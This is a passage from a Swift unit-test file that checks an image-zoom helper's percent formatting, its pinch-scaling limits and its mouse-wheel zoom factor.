        expectEqual(ImageZoom.percent(1.25), "125%")
    }
}

func imageZoomInputTests() {
    test("image zoom: pinch and wheel") {
        expectEqual(ImageZoom.scaled(2, by: 1.5), 3)
        expectEqual(ImageZoom.scaled(2, by: 100), 8)
        expectEqual(ImageZoom.scaled(0.2, by: 0.1), 0.1)
        expect(ImageZoom.wheelFactor(10) > 1 && ImageZoom.wheelFactor(-10) < 1 && ImageZoom.wheelFactor(0) == 1)
    }
}
